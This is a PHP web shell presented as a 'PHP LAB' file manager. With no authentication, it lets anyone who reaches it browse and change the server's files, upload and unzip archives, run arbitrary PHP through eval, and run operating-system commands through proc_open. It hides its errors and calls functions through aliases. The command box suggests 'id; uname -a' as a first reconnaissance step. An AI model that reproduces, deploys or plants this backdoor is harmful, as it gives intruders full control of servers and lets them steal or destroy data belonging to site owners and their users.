<?php
@error_reporting(0);

/* =======================
   FILE MANAGER CORE
======================= */
$fx = [
  'cwd'=>'getcwd','chd'=>'chdir','ls'=>'scandir','rm'=>'unlink',
  'rn'=>'rename','up'=>'move_uploaded_file','put'=>'file_put_contents',
  'get'=>'file_get_contents','sz'=>'filesize','is'=>'is_dir',
  'chm'=>'chmod','oct'=>'octdec','mt'=>'filemtime'
];

if (isset($_GET['d'])) $fx['chd']($_GET['d']);
$pwd  = $fx['cwd']();
$list = $fx['ls']($pwd);

/* =======================
   UTIL FUNCTIONS
======================= */
function humanSize($b){
    if ($b<=0) return '0 B';
    $u=['B','KB','MB','GB','TB'];
    $i=floor(log($b,1024));
    return round($b/pow(1024,$i),2).' '.$u[$i];
}
function dirSize($d){
    $s=0;
    foreach(@scandir($d)?:[] as $f){
        if($f=='.'||$f=='..')continue;
        $p="$d/$f";
        $s+=is_dir($p)?dirSize($p):filesize($p);
    }
    return $s;
}
function breadcrumb($p){
    $p=rtrim($p,'/');
    $o='📍 <a href="?d=/">/</a>';
    $b='';
    foreach(explode('/',$p) as $x){
        if(!$x)continue;
        $b.="/$x";
        $o.=" / <a href='?d=$b'>$x</a>";
    }
    return "<div style='margin:6px 0;font-size:13px'>$o</div>";
}
function chmodNum($p){
    return substr(sprintf('%o', fileperms($p)), -3);
}
function permRWX($p){
    $perm=fileperms($p);
    $m=['---','--x','-w-','-wx','r--','r-x','rw-','rwx'];
    return $m[($perm>>6)&7].$m[($perm>>3)&7].$m[$perm&7];
}

/* =======================
   UPLOAD
======================= */
$msg='';
if(!empty($_FILES['f']['name'])){
  $n=preg_replace('/[^a-zA-Z0-9_\.-]/','_',basename($_FILES['f']['name']));
  $msg=move_uploaded_file($_FILES['f']['tmp_name'],"$pwd/$n")
       ?"✅ Upload sukses":"❌ Upload gagal";
}

/* =======================
   ACTIONS
======================= */
if($_POST['a']=='rename') rename($_POST['src'],$_POST['dst']);
if($_POST['a']=='edit')   file_put_contents($_POST['src'],$_POST['dat']);
if(isset($_GET['del']))   unlink($_GET['del']);

/* =======================
   UNZIP
======================= */
$unzip_msg='';
if(isset($_GET['unzip'])){
  $z=$_GET['unzip'];
  if(is_file($z)&&preg_match('/\.zip$/i',$z)){
    $zip=new ZipArchive;
    if($zip->open($z)===TRUE){
      $dest=dirname($z).'/'.basename($z,'.zip');
      if(!is_dir($dest)) mkdir($dest,0755,true);
      $zip->extractTo($dest);
      $zip->close();
      $unzip_msg="✅ Unzip ke <b>$dest</b>";
    } else $unzip_msg="❌ Gagal unzip";
  }
}

/* =======================
   PHP PREVIEW
======================= */
$output=''; $code='';
if(isset($_GET['load'])&&is_file($_GET['load']))$code=file_get_contents($_GET['load']);
if(isset($_POST['phpcode'])){
  $code=$_POST['phpcode'];
  ob_start();
  try{eval("?>".$code);}catch(Throwable $e){echo $e->getMessage();}
  $output=ob_get_clean();
}

/* =======================
   LINUX CMD
======================= */
$cmd_output='';
if(isset($_POST['cmd'])){
  $p=proc_open($_POST['cmd'],[[ "pipe","r"],["pipe","w"],["pipe","w"]],$pipes,$pwd);
  if(is_resource($p)){
    fclose($pipes[0]);
    $cmd_output=stream_get_contents($pipes[1]).stream_get_contents($pipes[2]);
    fclose($pipes[1]);fclose($pipes[2]);proc_close($p);
  }
}

/* split */
$dirs=[];$files=[];
foreach($list as $f){
  if($f=='.'||$f=='..')continue;
  is_dir("$pwd/$f")?$dirs[]=$f:$files[]=$f;
}
?>
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<title>PHP LAB FULL</title>
<style>
body{margin:0;height:100vh;display:flex;background:#020617;color:#e2e8f0;font-family:monospace}
.left{width:55%;padding:10px;overflow:auto;border-right:2px solid #1e293b}
.right{flex:1;padding:10px;overflow:auto}
h2{color:#38bdf8}
table{width:100%;border-collapse:collapse}
td,th{border:1px solid #1e293b;padding:4px;font-size:13px}
a{color:#22d3ee;text-decoration:none}
.w{color:#22c55e;font-weight:bold}
.nw{color:#ef4444;font-weight:bold}
small{color:#94a3b8;font-size:11px}
textarea,input{width:100%;background:#020617;color:#e2e8f0;border:1px solid #334155}
button{background:#0284c7;color:#fff;border:none;padding:6px;margin-top:5px}
.output{background:#fff;color:#000;padding:8px;height:150px;overflow:auto}
pre{background:#000;color:#0f0;padding:10px;height:200px;overflow:auto}
.sep{color:#64748b;text-align:center}
</style>
</head>
<body>

<div class="left">
<h2>📁 File Manager</h2>
<?=breadcrumb($pwd)?><small><?=$pwd?></small><br><br>

<form method="POST" enctype="multipart/form-data">
<input type="file" name="f"><button>Upload</button>
</form>
<?=$msg?><br><?=$unzip_msg?><br><br>

<table>
<tr><th>Name</th><th>Size</th><th>Date</th><th>CHMOD</th><th>Action</th></tr>

<?php foreach($dirs as $f):
$p="$pwd/$f"; $c=is_writable($p)?'w':'nw'; ?>
<tr>
<td>📂 <a href="?d=<?=$p?>"><?=$f?></a></td>
<td><?=humanSize(dirSize($p))?></td>
<td><?=date('Y-m-d H:i',filemtime($p))?></td>
<td class="<?=$c?>"><?=chmodNum($p)?> <small>(<?=permRWX($p)?>)</small></td>
<td><a href="?r=<?=$p?>">Rename</a> | <a href="?del=<?=$p?>">Del</a></td>
</tr>
<?php endforeach ?>

<tr><td colspan="5" class="sep">— FILE —</td></tr>

<?php foreach($files as $f):
$p="$pwd/$f"; $c=is_writable($p)?'w':'nw'; ?>
<tr>
<td><?=$f?></td>
<td><?=humanSize(filesize($p))?></td>
<td><?=date('Y-m-d H:i',filemtime($p))?></td>
<td class="<?=$c?>"><?=chmodNum($p)?> <small>(<?=permRWX($p)?>)</small></td>
<td>
<a href="?e=<?=$p?>">Edit</a> |
<a href="?r=<?=$p?>">Rename</a> |
<?php if(preg_match('/\.zip$/i',$f)): ?>
<a href="?unzip=<?=$p?>" onclick="return confirm('Unzip file?')">Unzip</a> |
<?php endif ?>
<?php if(preg_match('/\.php$/i',$f)): ?>
<a href="?load=<?=$p?>">Preview</a> |
<?php endif ?>
<a href="?del=<?=$p?>">Del</a>
</td>
</tr>
<?php endforeach ?>
</table>

<?php
if(isset($_GET['r'])){
$f=$_GET['r'];
echo "<h3>Rename</h3><form method=POST>
<input type=hidden name=a value=rename>
<input type=hidden name=src value='$f'>
<input name=dst value='$f'><button>Rename</button></form><hr>";
}
if(isset($_GET['e'])&&is_file($_GET['e'])){
$f=$_GET['e'];$d=htmlspecialchars(file_get_contents($f));
echo "<h3>Edit</h3><form method=POST>
<input type=hidden name=a value=edit>
<input type=hidden name=src value='$f'>
<textarea name=dat style='height:200px'>$d</textarea>
<button>Save</button></form><hr>";
}
?>
</div>

<div class="right">
<h2>🧪 PHP Preview</h2>
<form method="POST">
<textarea name="phpcode" style="height:200px"><?=htmlspecialchars($code ?: "<?php\necho 'hello';\n?>")?></textarea>
<button>Run PHP</button>
</form>
<div class="output"><?=$output?></div>

<hr>
<h2>🖥 Linux CMD</h2>
<form method="POST">
<input name="cmd" placeholder="id; uname -a">
<button>Run CMD</button>
</form>
<pre><?=htmlspecialchars($cmd_output)?></pre>
</div>

</body>
</html>